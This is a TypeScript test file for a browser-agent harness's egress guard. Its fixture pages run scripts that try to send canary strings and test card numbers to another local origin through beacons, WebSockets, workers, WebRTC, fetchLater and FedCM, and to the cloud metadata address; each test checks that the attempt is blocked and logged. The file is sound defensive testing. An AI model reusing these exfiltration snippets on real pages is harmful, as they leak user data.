/**
 * Every way a page can send bytes somewhere, tried through the real harness.
 *
 * Request interception sees most of them. It does not see a WebSocket, a shared worker, or
 * anything that is not HTTP (WebRTC, QUIC, a name lookup). Each has its own defence, and each
 * defence has a test here that fails if it stops working: a browser upgrade that renames a
 * command-line switch must fail loudly, not quietly open a way out.
 */
import { createHash } from 'node:crypto';
import { createSocket } from 'node:dgram';
import { createServer, type IncomingMessage, type Server } from 'node:http';
import { type AddressInfo, createServer as createTcpServer, type Socket } from 'node:net';
import { networkInterfaces } from 'node:os';
import type { Duplex } from 'node:stream';
import type { AgentRef, Journey, ScriptedAction } from '@agentrypoint/spec';
import { type Browser, chromium, type LaunchOptions, type Page } from 'playwright';
import { afterAll, beforeAll, describe, expect, test, vi } from 'vitest';
import {
  bindEgress,
  createAdapter,
  type EgressProxy,
  egressLaunchOptions,
  networkLog,
  PLAYWRIGHT_DISABLED_FEATURES,
  startEgressProxy,
} from './index.ts';

vi.setConfig({ testTimeout: 90_000, hookTimeout: 60_000 });

interface Origin {
  url: string;
  port: number;
  /** `METHOD /path body` for each HTTP request received. */
  requests: string[];
  /** Each WebSocket that was opened, and each text frame received on one. */
  sockets: string[];
  close(): Promise<void>;
}

/** Read one small masked text frame from a browser. Enough for a test; not a WebSocket library. */
function textOf(frame: Buffer): string | null {
  const length = (frame[1] ?? 0) & 0x7f;
  if (((frame[0] ?? 0) & 0x0f) !== 1 || length >= 126) return null;
  const mask = frame.subarray(2, 6);
  const bytes = frame.subarray(6, 6 + length).map((byte, index) => byte ^ (mask[index % 4] ?? 0));
  return Buffer.from(bytes).toString('utf8');
}

function serve(
  handler: (path: string, message: IncomingMessage) => { type: string; body: string } | null,
): Promise<Origin> {
  const requests: string[] = [];
  const sockets: string[] = [];
  // An upgraded socket is no longer the server's to close, so it is kept here to be closed with it.
  const upgraded = new Set<Duplex>();
  const server: Server = createServer((message, reply) => {
    let body = '';
    message.on('data', (chunk: Buffer) => {
      body += chunk.toString('utf8');
    });
    message.on('end', () => {
      requests.push(`${message.method} ${message.url}${body ? ` ${body.slice(0, 60)}` : ''}`);
      reply.setHeader('access-control-allow-origin', '*');
      const answer = handler((message.url ?? '/').split('?')[0] ?? '/', message);
      if (!answer) return; // never answers
      reply.setHeader('content-type', answer.type);
      reply.end(answer.body);
    });
  });
  server.on('upgrade', (message: IncomingMessage, socket: Duplex) => {
    const accept = createHash('sha1')
      .update(`${message.headers['sec-websocket-key']}258EAFA5-E914-47DA-95CA-C5AB0DC85B11`)
      .digest('base64');
    socket.on('error', () => undefined);
    upgraded.add(socket);
    socket.on('close', () => upgraded.delete(socket));
    socket.write(
      `HTTP/1.1 101 Switching Protocols\r\nUpgrade: websocket\r\nConnection: Upgrade\r\nSec-WebSocket-Accept: ${accept}\r\n\r\n`,
    );
    sockets.push(`opened ${message.url}`);
    socket.on('data', (frame: Buffer) => {
      const text = textOf(frame);
      if (text === null) return;
      sockets.push(text);
      // Answer every message, so the page can tell a working socket from a dead one.
      const reply = Buffer.from(`got ${text}`, 'utf8');
      socket.write(Buffer.concat([Buffer.from([0x81, reply.length]), reply]));
    });
  });
  return new Promise((resolve) => {
    server.listen(0, '127.0.0.1', () => {
      const { port } = server.address() as AddressInfo;
      resolve({
        url: `http://127.0.0.1:${port}`,
        port,
        requests,
        sockets,
        close: () =>
          new Promise((done) => {
            server.close(() => done());
            server.closeAllConnections();
            for (const socket of upgraded) socket.destroy();
          }),
      });
    });
  });
}

const html = (body: string): { type: string; body: string } => ({ type: 'text/html; charset=utf-8', body });
const script = (body: string): { type: string; body: string } => ({ type: 'text/javascript', body });

/** A UDP port that counts what reaches it: the only way to see traffic that is not HTTP. */
async function udpListener(): Promise<{ port: number; count: () => number; close: () => void }> {
  const socket = createSocket('udp4');
  let received = 0;
  socket.on('message', () => received++);
  await new Promise<void>((resolve) => socket.bind(0, '0.0.0.0', resolve));
  return { port: socket.address().port, count: () => received, close: () => socket.close() };
}

let other: Origin;
let lab: Origin;
let udp: Awaited<ReturnType<typeof udpListener>>;
let proxy: EgressProxy;
let browser: Browser;

beforeAll(async () => {
  udp = await udpListener();
  other = await serve((path) => {
    if (path.startsWith('/events')) return { type: 'text/event-stream', body: 'data: hello\n\n' };
    return { type: 'text/plain', body: 'this is not the shop' };
  });
  const O = other.url;
  lab = await serve((path) => {
    if (path === '/worker.js') {
      return script(
        `fetch('${O}/worker-post', { method: 'POST', body: 'from a worker', mode: 'no-cors' }).catch(() => {});
fetch('${O}/worker-read?c=AP-CANARY-WORKER1234', { mode: 'no-cors' }).catch(() => {});`,
      );
    }
    if (path === '/shared.js') {
      return script(
        `fetch('${O}/shared-post', { method: 'POST', body: 'from a shared worker', mode: 'no-cors' }).catch(() => {}); onconnect = () => {};`,
      );
    }
    if (path === '/said') return { type: 'text/plain', body: 'noted' };
    if (path === '/next') return html('<!doctype html><title>Next</title><main><a href="/">Home</a></main>');
    return html(`<!doctype html><html lang="en"><head><title>Ways out</title>
<link rel="prefetch" href="${O}/prefetch?c=AP-CANARY-PREFETCH12">
<link rel="preload" as="image" href="${O}/preload?c=AP-CANARY-PRELOAD123">
<link rel="preconnect" href="${O}">
</head><body><main><h1>Ways out</h1>
<a href="/next">Next</a>
<a href="/next" ping="${O}/link-ping">Link with a ping</a>
<form id="blank" method="post" action="${O}/form-in-new-window" target="_blank"><input name="a" value="1" aria-label="A"></form>
<script>
navigator.sendBeacon('${O}/beacon', 'from a beacon');
fetch('${O}/keepalive', { method: 'POST', body: 'kept alive', keepalive: true, mode: 'no-cors' }).catch(() => {});
new EventSource('${O}/events-with-canary?c=AP-CANARY-EVENTSRC12');
new EventSource('${O}/events');
new Image().src = '${O}/pixel?c=AP-CANARY-IMAGE12345';
try { new WebTransport('https://127.0.0.1:${udp.port}/transport'); } catch (error) {}
new Worker('/worker.js');
try { new SharedWorker('/shared.js'); } catch (error) {}
const away = new WebSocket('ws://127.0.0.1:${other.port}/collect');
away.onopen = () => away.send('leak AP-CANARY-SOCKET1234');
const home = new WebSocket('ws://' + location.host + '/chat');
home.onopen = () => home.send('hello shop');
home.onmessage = (event) => {
  fetch('/said?reply=' + encodeURIComponent(event.data));
  if (event.data === 'got hello shop') home.send('order AP-CANARY-HOMESOCK12');
};
document.getElementById('blank').submit();
</script></main></body></html>`);
  });
  proxy = await startEgressProxy({ allowLocalhost: true });
  browser = await chromium.launch(egressLaunchOptions(proxy));
});

afterAll(async () => {
  await browser?.close();
  await proxy?.close();
  await lab?.close();
  await other?.close();
  udp?.close();
});

function journeyFor(site: string, steps: ScriptedAction[]): [Journey, AgentRef] {
  const agent: AgentRef = { harness: 'scripted', script: steps };
  return [
    {
      name: 'ways-out',
      site,
      goal: 'Stay in the shop.',
      stop_before: null,
      runs: 1,
      agents: [agent],
      success: [{ url_contains: '/' }],
      limits: { max_steps: 10, timeout_seconds: 60 },
      allow_domains: [],
      mode: 'standard',
    },
    agent,
  ];
}

describe('ways out of a page', () => {
  test('nothing but a plain read reaches another site, whichever way the page tries to send it', async () => {
    const context = await browser.newContext({ serviceWorkers: 'block', acceptDownloads: false });
    bindEgress(context, proxy);
    try {
      const page = await context.newPage();
      const [journey, agent] = journeyFor(`${lab.url}/`, [{ click: 'Link with a ping' }]);
      const adapter = createAdapter('scripted');
      await adapter.start(journey, { page, journey, agent, model: null, runDir: '', allowLocalhost: true });
      // The page fires everything as it loads. The same-site socket takes two round trips, which on a
      // busy machine is more than the second a poll waits for unless told otherwise.
      await expect
        .poll(() => lab.requests.some((line) => line.includes('/said?reply=got%20hello%20shop')), {
          timeout: 20_000,
        })
        .toBe(true);
      await adapter.step();
      await page.waitForTimeout(2000);

      // What the other site received. A plain read is allowed, so that shops render; nothing else is.
      expect(other.requests).toEqual(['GET /events']);
      // No WebSocket was opened to it, and no frame arrived.
      expect(other.sockets).toEqual([]);
      // Nothing left the browser that was not HTTP.
      expect(udp.count()).toBe(0);

      const { findings } = await adapter.evidence();
      // The page's own script did all of this, not the agent: each attempt is stopped and logged,
      // and none is a finding against the agent.
      expect(findings.map((finding) => finding.kind)).not.toContain('canary_leak');
      expect(findings.map((finding) => finding.kind)).not.toContain('offsite_navigation_blocked');
      const leaks = networkLog(adapter)
        .filter((entry) => entry.code === 'page_script_carried_canary')
        .map((entry) => entry.reason ?? '');
      // The canary was tried in a prefetch, a preload, an image, an event stream and a worker's request...
      for (const path of ['/prefetch', '/preload', '/pixel', '/events-with-canary', '/worker-read']) {
        expect(
          leaks.some((detail) => detail.includes(`${other.url}${path}`)),
          path,
        ).toBe(true);
      }
      // ...and over two WebSockets: one to another site, and one to the shop itself.
      expect(leaks).toContain(
        `The page tried to send the canary over a WebSocket to ws://127.0.0.1:${other.port}/collect. The socket was closed and nothing was sent.`,
      );
      expect(leaks).toContain(
        `The page tried to send the canary over a WebSocket to ws://127.0.0.1:${lab.port}/chat. The socket was closed and nothing was sent.`,
      );
      // The form sent into a new window was the page's doing as it loaded, not an action of the
      // agent's: stopped and logged as such.
      expect(
        networkLog(adapter)
          .filter((entry) => entry.code === 'offsite_not_by_agent')
          .map((entry) => entry.url),
      ).toContain(`${other.url}/form-in-new-window`);

      // A socket to the shop itself works both ways, until it is used to carry the canary.
      expect(lab.sockets).toEqual(['opened /chat', 'hello shop']);

      // Each attempt is in the log with what was done about it.
      const log = networkLog(adapter)
        .filter((entry) => entry.url.startsWith(other.url) || entry.resource === 'websocket')
        .map(
          (entry) =>
            `${entry.outcome} ${entry.method} ${entry.resource} ${entry.url.replace(other.url, 'OTHER')}`,
        );
      for (const line of [
        'blocked POST ping OTHER/beacon',
        'blocked POST ping OTHER/link-ping',
        'blocked POST fetch OTHER/keepalive',
        'blocked POST fetch OTHER/worker-post',
        'blocked POST document OTHER/form-in-new-window',
        `blocked GET websocket ws://127.0.0.1:${other.port}/collect`,
        `allowed GET websocket ws://127.0.0.1:${lab.port}/chat`,
        'allowed GET eventsource OTHER/events',
      ]) {
        expect(log, line).toContain(line);
      }
      // The form's new window was closed.
      expect(context.pages()).toHaveLength(1);
      await adapter.stop();
    } finally {
      await context.close();
    }
  });

  test('a message the page sends down its own socket on the payment step is dropped, and recorded', async () => {
    const shop = await serve(() =>
      html(`<!doctype html><title>Shop</title><main><h1>Shop</h1>
<button onclick="history.pushState({}, '', '/checkout/payment'); setTimeout(() => socket.send('card 4111 1111 1111 1111'), 200)">Weiter</button>
<script>const socket = new WebSocket('ws://' + location.host + '/live'); socket.onopen = () => socket.send('hello');</script></main>`),
    );
    const context = await browser.newContext({ serviceWorkers: 'block', acceptDownloads: false });
    bindEgress(context, proxy);
    try {
      const page = await context.newPage();
      const [journey, agent] = journeyFor(`${shop.url}/`, [{ click: 'Weiter' }]);
      const adapter = createAdapter('scripted');
      await adapter.start(journey, { page, journey, agent, model: null, runDir: '', allowLocalhost: true });
      await expect.poll(() => shop.sockets, { timeout: 20_000 }).toEqual(['opened /live', 'hello']);
      await adapter.step();
      await page.waitForTimeout(1500);
      // The shop never received the message sent on the payment step...
      expect(shop.sockets).toEqual(['opened /live', 'hello']);
      // ...and the run says a message was dropped, as it does for a request refused there.
      const dropped = `A message the page sent over a WebSocket on the payment step was not passed on: ws://127.0.0.1:${shop.port}/live.`;
      const { findings } = await adapter.evidence();
      expect(findings.filter((finding) => finding.kind === 'payment_blocked').map((f) => f.detail)).toEqual([
        dropped,
      ]);
      expect(
        networkLog(adapter).filter((entry) => entry.resource === 'websocket' && entry.outcome === 'blocked'),
      ).toEqual([
        {
          method: 'SEND',
          url: `ws://127.0.0.1:${shop.port}/live`,
          resource: 'websocket',
          top: false,
          seen: 'request',
          outcome: 'blocked',
          reason: dropped,
        },
      ]);
      await adapter.stop();
    } finally {
      await context.close();
      await shop.close();
    }
  });

  test('a page that has left the payment step sends nothing down a socket until the agent acts again', async () => {
    // One message goes from the payment step, which the page leaves in the same breath, and one
    // after it has left. Nothing waits in between.
    const shop = await serve(() =>
      html(`<!doctype html><title>Shop</title><main><h1>Shop</h1>
<button onclick="history.pushState({}, '', '/checkout/payment'); socket.send('card 4111 1111 1111 1111'); history.pushState({}, '', '/done'); socket.send('and after')">Weiter</button>
<script>const socket = new WebSocket('ws://' + location.host + '/live'); socket.onopen = () => socket.send('hello');</script></main>`),
    );
    const context = await browser.newContext({ serviceWorkers: 'block', acceptDownloads: false });
    bindEgress(context, proxy);
    try {
      const page = await context.newPage();
      const [journey, agent] = journeyFor(`${shop.url}/`, [{ click: 'Weiter' }]);
      const adapter = createAdapter('scripted');
      await adapter.start(journey, { page, journey, agent, model: null, runDir: '', allowLocalhost: true });
      await expect.poll(() => shop.sockets, { timeout: 20_000 }).toEqual(['opened /live', 'hello']);
      await adapter.step();
      await page.waitForTimeout(1500);
      expect(shop.sockets).toEqual(['opened /live', 'hello']);
      const { findings } = await adapter.evidence();
      const dropped = findings.filter((finding) => finding.kind === 'payment_blocked').map((f) => f.detail);
      expect(dropped.length).toBeGreaterThan(0);
      expect(new Set(dropped)).toEqual(
        new Set([
          `A message the page sent over a WebSocket on the payment step was not passed on: ws://127.0.0.1:${shop.port}/live.`,
        ]),
      );
      await adapter.stop();
    } finally {
      await context.close();
      await shop.close();
    }
  });

  test('a page that has left the payment step opens no socket until the agent acts again', async () => {
    const shop = await serve(() =>
      html(`<!doctype html><title>Shop</title><main><h1>Shop</h1>
<button onclick="const open = (path) => { const s = new WebSocket('ws://' + location.host + path); s.onopen = () => s.send('card 4242'); }; history.pushState({}, '', '/checkout/payment'); open('/from-it'); history.pushState({}, '', '/done'); open('/after-it')">Weiter</button></main>`),
    );
    const context = await browser.newContext({ serviceWorkers: 'block', acceptDownloads: false });
    bindEgress(context, proxy);
    try {
      const page = await context.newPage();
      const [journey, agent] = journeyFor(`${shop.url}/`, [{ click: 'Weiter' }]);
      const adapter = createAdapter('scripted');
      await adapter.start(journey, { page, journey, agent, model: null, runDir: '', allowLocalhost: true });
      await adapter.step();
      await page.waitForTimeout(1500);
      expect(shop.sockets).toEqual([]);
      const { findings } = await adapter.evidence();
      expect(
        findings
          .filter((finding) => finding.kind === 'payment_blocked')
          .map((f) => f.detail)
          .sort(),
      ).toEqual([
        `A WebSocket opened on the payment step was refused: ws://127.0.0.1:${shop.port}/after-it.`,
        `A WebSocket opened on the payment step was refused: ws://127.0.0.1:${shop.port}/from-it.`,
      ]);
      await adapter.stop();
    } finally {
      await context.close();
      await shop.close();
    }
  });

  test('a WebSocket to a private address is refused and recorded', async () => {
    const site = await serve(() =>
      html(`<!doctype html><title>Sockets</title><main><h1>Sockets</h1><a href="/">Home</a>
<script>new WebSocket('ws://169.254.169.254/latest'); new WebSocket('ws://10.0.0.1:8080/admin');</script></main>`),
    );
    const context = await browser.newContext({ serviceWorkers: 'block', acceptDownloads: false });
    bindEgress(context, proxy);
    try {
      const page = await context.newPage();
      const [journey, agent] = journeyFor(`${site.url}/`, [{ click: 'Home' }]);
      const adapter = createAdapter('scripted');
      await adapter.start(journey, { page, journey, agent, model: null, runDir: '', allowLocalhost: true });
      await adapter.step();
      const details = (await adapter.evidence()).findings
        .filter((finding) => finding.kind === 'private_address_blocked')
        .map((finding) => finding.detail);
      expect(details).toEqual([
        'A request to 169.254.169.254 was blocked: it is a cloud metadata address.',
        'A request to 10.0.0.1 was blocked: it is a private network address.',
      ]);
      expect(
        proxy.connections.some((entry) => entry.host === '169.254.169.254' || entry.host === '10.0.0.1'),
      ).toBe(false);
      await adapter.stop();
    } finally {
      await context.close();
      await site.close();
    }
  });
});

describe("a dedicated worker's WebSocket: the guard's route never sees it, so the proxy holds it", () => {
  // `routeWebSocket` works by a script in each page, and no such script runs in a worker. Every
  // socket goes through the egress proxy, though, and a `ws://` socket's opening request is plain
  // text there. So the proxy puts it to the guard's own socket rule.
  interface WorkerRun {
    site: Origin;
    findings: { kind: string; detail: string }[];
    blocked: string[];
    /** What the log says the page's own script tried to send with the canary in it. */
    carried: string[];
  }

  /**
   * Open a page that starts a worker, and look at what the run recorded once `settled` says the
   * chain has finished: the worker starts, asks the proxy, is ruled on, opens, sends, and the proxy
   * reads what it sent. No fixed wait: the look is repeated until `settled` holds, for at most 10 s,
   * and the test's own expectations then say what is missing if it never did.
   */
  async function driveWorker(
    path: string,
    worker: string,
    page: string,
    settled: (run: WorkerRun) => boolean,
  ): Promise<WorkerRun> {
    const site = await serve((asked) =>
      asked === '/worker.js'
        ? script(worker.replaceAll('OTHER_PORT', String(other.port)))
        : html(`<!doctype html><title>Worker</title><main><h1>Worker</h1><a href="${path}">Again</a>
<script>new Worker('/worker.js');${page}</script></main>`),
    );
    const context = await browser.newContext({ serviceWorkers: 'block', acceptDownloads: false });
    bindEgress(context, proxy);
    try {
      const tab = await context.newPage();
      const [journey, agent] = journeyFor(`${site.url}${path}`, [{ click: 'Again' }]);
      const adapter = createAdapter('scripted');
      await adapter.start(journey, {
        page: tab,
        journey,
        agent,
        model: null,
        runDir: '',
        allowLocalhost: true,
      });
      const look = async (): Promise<WorkerRun> => ({
        site,
        findings: (await adapter.evidence()).findings,
        blocked: networkLog(adapter)
          .filter(
            (entry) =>
              entry.resource === 'websocket' && entry.outcome === 'blocked' && entry.method !== 'SEND',
          )
          .map((entry) => `${entry.seen} ${entry.url}`),
        carried: networkLog(adapter)
          .filter((entry) => entry.code === 'page_script_carried_canary')
          .map((entry) => entry.reason ?? ''),
      });
      const deadline = Date.now() + 10_000;
      let run = await look();
      while (!settled(run) && Date.now() < deadline) {
        await tab.waitForTimeout(100);
        run = await look();
      }
      await adapter.stop();
      return run;
    } finally {
      await context.close();
    }
  }

  test("a worker that sends the canary down a ws:// socket to another site: refused, and logged as the page script's", async () => {
    other.sockets.length = 0;
    const { site, findings, blocked, carried } = await driveWorker(
      '/',
      `const s = new WebSocket('ws://127.0.0.1:OTHER_PORT/from-worker'); s.onopen = () => s.send('worker AP-CANARY-WORKERWS1');`,
      '',
      (run) => run.carried.length > 0,
    );
    try {
      // The other site was never connected to, and nothing reached it.
      expect(other.sockets).toEqual([]);
      expect(carried).toContain(
        `The page tried to send the canary over a WebSocket to ws://127.0.0.1:${other.port}/from-worker. The socket was closed and nothing was sent.`,
      );
      // A worker is the page's script, not the agent.
      expect(findings.map((finding) => finding.kind)).not.toContain('canary_leak');
      expect(blocked).toEqual([`connection ws://127.0.0.1:${other.port}/from-worker`]);
    } finally {
      await site.close();
    }
  });

  test("the limit: a worker's wss:// socket is encrypted end to end, so the proxy sees only the host, and a host that may be read from is let through", async () => {
    let first: number | undefined;
    const open = new Set<Socket>();
    const remote = createTcpServer((socket) => {
      open.add(socket);
      socket.on('close', () => open.delete(socket));
      socket.on('error', () => undefined);
      socket.once('data', (chunk: Buffer) => {
        first = chunk[0];
      });
    });
    await new Promise<void>((listening) => remote.listen(0, '127.0.0.1', listening));
    const { port } = remote.address() as AddressInfo;
    const from = proxy.connections.length;
    const { site } = await driveWorker(
      '/',
      `new WebSocket('wss://127.0.0.1:${port}/from-worker');`,
      '',
      () => first !== undefined,
    );
    try {
      // A TLS handshake arrived: whatever the socket would have carried could have followed it.
      expect(first).toBe(0x16);
      expect(proxy.connections.slice(from)).toContainEqual({
        via: 'tunnel',
        host: '127.0.0.1',
        port,
        outcome: 'allowed',
      });
    } finally {
      await site.close();
      await new Promise<void>((closed) => {
        remote.close(() => closed());
        for (const socket of open) socket.destroy();
      });
    }
  });

  test('on the payment step a socket to the shop itself is refused, from a worker and from the page, and both are recorded', async () => {
    const { site, findings, blocked } = await driveWorker(
      '/checkout/payment',
      `const s = new WebSocket('ws://' + location.host + '/from-worker'); s.onopen = () => s.send('card 4111');`,
      `const p = new WebSocket('ws://' + location.host + '/from-page'); p.onopen = () => p.send('card 4242');`,
      (run) => run.findings.filter((finding) => finding.kind === 'payment_blocked').length >= 2,
    );
    try {
      expect(site.sockets).toEqual([]);
      const refusals = findings.filter((finding) => finding.kind === 'payment_blocked').map((f) => f.detail);
      expect(refusals).toContain(
        `A WebSocket opened on the payment step was refused: ws://127.0.0.1:${site.port}/from-worker.`,
      );
      expect(refusals).toContain(
        `A WebSocket opened on the payment step was refused: ws://127.0.0.1:${site.port}/from-page.`,
      );
      // The worker's was refused by the proxy, the page's by the guard's route.
      expect(blocked.sort()).toEqual([
        `connection ws://127.0.0.1:${site.port}/from-worker`,
        `request ws://127.0.0.1:${site.port}/from-page`,
      ]);
    } finally {
      await site.close();
    }
  });

  test("before the payment step a worker's socket to the shop itself still works", async () => {
    const { site, findings, blocked } = await driveWorker(
      '/',
      `const s = new WebSocket('ws://' + location.host + '/from-worker'); s.onopen = () => s.send('hello from a worker');`,
      '',
      (run) => run.site.sockets.includes('hello from a worker'),
    );
    try {
      expect(site.sockets).toEqual(['opened /from-worker', 'hello from a worker']);
      expect(findings).toEqual([]);
      expect(blocked).toEqual([]);
    } finally {
      await site.close();
    }
  });
});

describe('what is not HTTP: the switches the browser is started with', () => {
  // Each of these is checked against a browser started without the switch, so that the test
  // shows the way out exists and is closed, not merely that nothing happened to arrive.
  const proxyOnly = (): LaunchOptions => ({ proxy: { server: proxy.server, bypass: '<-loopback>' } });
  const lan = Object.values(networkInterfaces())
    .flat()
    .find((entry) => entry && entry.family === 'IPv4' && !entry.internal)?.address;

  async function datagramsFrom(options: LaunchOptions, attempt: string): Promise<number> {
    const listener = await udpListener();
    const started = await chromium.launch(options);
    try {
      const page = await started.newPage();
      await page.evaluate(attempt.replaceAll('PORT', String(listener.port))).catch(() => undefined);
      return listener.count();
    } finally {
      await started.close();
      listener.close();
    }
  }

  test('WebRTC sends nothing straight to an address: no UDP leaves except through the proxy', async () => {
    const targets = ['127.0.0.1', ...(lan ? [lan] : [])];
    const attempt = `(async () => {
      const connection = new RTCPeerConnection({ iceServers: ${JSON.stringify(targets)}.map((address) => ({ urls: 'stun:' + address + ':PORT' })) });
      connection.createDataChannel('probe');
      await connection.setLocalDescription(await connection.createOffer());
      await new Promise((resolve) => setTimeout(resolve, 3500));
      connection.close();
    })()`;
    // Without the switch the browser sends UDP straight to the address: the way out is real.
    expect(await datagramsFrom(proxyOnly(), attempt)).toBeGreaterThan(0);
    // As the harness starts it, nothing arrives.
    expect(await datagramsFrom(egressLaunchOptions(proxy), attempt)).toBe(0);
  });

  test('WebTransport sends no UDP: with the proxy set, the browser has no direct route for it', async () => {
    // WebTransport only exists on a secure page, so each browser opens one on this machine first.
    const attempt = async (options: LaunchOptions): Promise<number> => {
      const listener = await udpListener();
      const started = await chromium.launch(options);
      try {
        const page = await started.newPage();
        await page.goto(`${lab.url}/next`);
        await page.evaluate(`(async () => {
          const transport = new WebTransport('https://127.0.0.1:${listener.port}/x');
          await Promise.race([transport.ready.catch(() => undefined), new Promise((resolve) => setTimeout(resolve, 2500))]);
        })()`);
        return listener.count();
      } finally {
        await started.close();
        listener.close();
      }
    };
    // A browser with no proxy sends QUIC packets straight to the address: the way out is real.
    expect(await attempt({})).toBeGreaterThan(0);
    // It is the proxy setting that closes it. `--disable-quic` alone does not stop WebTransport in
    // this Chromium, so that switch is kept as a second line and is not what this test relies on.
    expect(await attempt(proxyOnly())).toBe(0);
    expect(await attempt(egressLaunchOptions(proxy))).toBe(0);
  });

  test('the browser cannot look a name up itself: only the proxy resolves names', async () => {
    // Started with the harness's switches but with no proxy to send through, a name goes nowhere.
    const { proxy: _unused, ...withoutProxy } = egressLaunchOptions(proxy);
    const direct = await chromium.launch(withoutProxy);
    const plain = await chromium.launch();
    try {
      const url = `http://localhost:${lab.port}/next`;
      // A browser with no switches resolves the name and loads the page: the test can tell the two apart.
      const loaded = await (await plain.newPage()).goto(url);
      expect(loaded?.status()).toBe(200);
      await expect((await direct.newPage()).goto(url)).rejects.toThrow(/ERR_NAME_NOT_RESOLVED/);
    } finally {
      await direct.close();
      await plain.close();
    }
  });

  test('every switch the harness relies on is one it passes', () => {
    const { args = [], proxy: settings, ignoreDefaultArgs } = egressLaunchOptions(proxy);
    expect(args).toEqual([
      '--force-webrtc-ip-handling-policy=disable_non_proxied_udp',
      '--disable-quic',
      '--disable-shared-workers',
      '--host-resolver-rules=MAP * ~NOTFOUND , EXCLUDE 127.0.0.1',
      '--disable-blink-features=FetchLaterAPI,FedCm',
      `--disable-features=${PLAYWRIGHT_DISABLED_FEATURES},Reporting,NetworkErrorLogging`,
    ]);
    // Playwright's own list is taken out, and given back inside the harness's one.
    expect(ignoreDefaultArgs).toEqual([`--disable-features=${PLAYWRIGHT_DISABLED_FEATURES}`]);
    // Loopback goes through the proxy too: a browser normally leaves it out.
    expect(settings).toEqual({ server: proxy.server, bypass: '<-loopback>' });
  });

  test("Playwright's own list of switched-off features is kept: the browser is started with one list, holding both", async () => {
    /** The `--disable-features` switches a browser is really started with. */
    const featureSwitches = async (options: LaunchOptions): Promise<string[]> => {
      const server = await chromium.launchServer(options);
      try {
        return (server.process().spawnargs ?? []).filter((arg) => arg.startsWith('--disable-features='));
      } finally {
        await server.close();
      }
    };
    // If a Playwright upgrade changes its list, this fails, and the constant must be brought up to
    // date: otherwise the harness would drop a feature Playwright needs switched off.
    expect(await featureSwitches({})).toEqual([`--disable-features=${PLAYWRIGHT_DISABLED_FEATURES}`]);
    // Two switches of that name would not add up: the browser keeps only one of them.
    expect(await featureSwitches(egressLaunchOptions(proxy))).toEqual([
      `--disable-features=${PLAYWRIGHT_DISABLED_FEATURES},Reporting,NetworkErrorLogging`,
    ]);
  });

  test('a shared worker cannot run: interception would never see what it sent', async () => {
    const page = `<!doctype html><title>Shared</title><h1>Shared</h1><script>
try { new SharedWorker('/shared.js'); } catch (error) {}</script>`;
    const site = await serve((path) =>
      path === '/shared.js'
        ? script(
            `fetch('${other.url}/shared-baseline', { method: 'POST', body: 'x', mode: 'no-cors' }).catch(() => {}); onconnect = () => {};`,
          )
        : html(page),
    );
    const sent = async (options: LaunchOptions): Promise<boolean> => {
      other.requests.length = 0;
      const started = await chromium.launch(options);
      try {
        const tab = await started.newPage();
        await tab.goto(`${site.url}/`);
        await tab.waitForTimeout(1500);
        return other.requests.some((line) => line.startsWith('POST /shared-baseline'));
      } finally {
        await started.close();
      }
    };
    try {
      expect(await sent(proxyOnly())).toBe(true);
      expect(await sent(egressLaunchOptions(proxy))).toBe(false);
    } finally {
      await site.close();
    }
  });
});

describe('requests the browser makes for a page, which interception never sees', () => {
  // Request interception is attached to the page. A request the browser itself makes on a page's
  // behalf does not come from the page's loader, so no rule that reads requests is ever asked
  // about it. Each of these is tried through the real harness, with the guard installed, against a
  // browser that has the feature and one started as the harness starts it.
  const proxyOnly = (): LaunchOptions => ({ proxy: { server: proxy.server, bypass: '<-loopback>' } });

  /**
   * Open a page that tries one way out and say what the other site received. With `guarded`, the
   * harness drives and its rules are on; without, the page is simply opened behind the proxy.
   */
  async function receivedFrom(
    options: LaunchOptions,
    attempt: string,
    guarded = true,
  ): Promise<{ arrived: string[]; seen: string[]; findings: string[]; carried: string[] }> {
    other.requests.length = 0;
    const site = await serve(() =>
      html(`<!doctype html><title>Out</title><main><h1>Out</h1><a href="/">Home</a>
<script>${attempt.replaceAll('OTHER', other.url)}</script></main>`),
    );
    const started = await chromium.launch(options);
    const context = await started.newContext({ serviceWorkers: 'block', acceptDownloads: false });
    bindEgress(context, proxy);
    try {
      const page = await context.newPage();
      if (!guarded) {
        await page.goto(`${site.url}/`);
        await page.waitForTimeout(2500);
        return { arrived: [...new Set(other.requests)], seen: [], findings: [], carried: [] };
      }
      const [journey, agent] = journeyFor(`${site.url}/`, [{ click: 'Home' }]);
      const adapter = createAdapter('scripted');
      await adapter.start(journey, { page, journey, agent, model: null, runDir: '', allowLocalhost: true });
      await adapter.step();
      await page.waitForTimeout(2500);
      const seen = networkLog(adapter)
        .filter((entry) => entry.url.startsWith(other.url))
        .map((entry) => `${entry.outcome} ${entry.seen} ${entry.method} ${entry.url.replace(other.url, '')}`);
      const findings = (await adapter.evidence()).findings.map(
        (finding) => `${finding.kind}: ${finding.detail}`,
      );
      const carried = networkLog(adapter)
        .filter((entry) => entry.code === 'page_script_carried_canary')
        .map((entry) => entry.reason ?? '');
      await adapter.stop();
      return { arrived: [...new Set(other.requests)], seen, findings, carried };
    } finally {
      await context.close();
      await started.close();
      await site.close();
    }
  }

  test('a deferred fetch cannot be made: it would send a POST that interception never sees', async () => {
    const attempt = `try { fetchLater('OTHER/later', { method: 'POST', body: 'order AP-CANARY-FETCHLATER1', activateAfter: 0 }); } catch (error) {}`;
    // The way out is real: with the feature, and no rules, the POST arrives at another site.
    const open = await receivedFrom(proxyOnly(), attempt, false);
    expect(open.arrived).toEqual(['POST /later order AP-CANARY-FETCHLATER1']);
    // With the harness's rules on, interception still does not see it, but the proxy does: a plain
    // request's address and method can be read there, and a POST to another site is refused.
    const held = await receivedFrom(proxyOnly(), attempt);
    expect(held.arrived).toEqual([]);
    // (The browser may try a refused request a second time. Each try is refused.)
    expect([...new Set(held.seen)]).toEqual(['blocked connection POST /later']);
    // As the harness starts the browser, the page has no such function to call. That also covers
    // HTTPS, where the proxy cannot read a request.
    const after = await receivedFrom(egressLaunchOptions(proxy), attempt);
    expect(after.arrived).toEqual([]);
    expect(after.seen).toEqual([]);
  });

  test("a sign-in look-up (FedCM) cannot be made: the browser would fetch addresses of the page's choosing", async () => {
    const attempt = `try { navigator.credentials.get({ identity: { providers: [{ configURL: 'OTHER/fedcm.json?c=AP-CANARY-FEDCM12345', clientId: 'x', nonce: 'n' }] } }).catch(() => {}); } catch (error) {}`;
    const open = await receivedFrom(proxyOnly(), attempt, false);
    expect(open.arrived).toContain('GET /fedcm.json?c=AP-CANARY-FEDCM12345');
    // With the rules on, the proxy refuses the address with the canary in it, and logs it as the
    // page script's: the agent did not ask for it.
    const held = await receivedFrom(proxyOnly(), attempt);
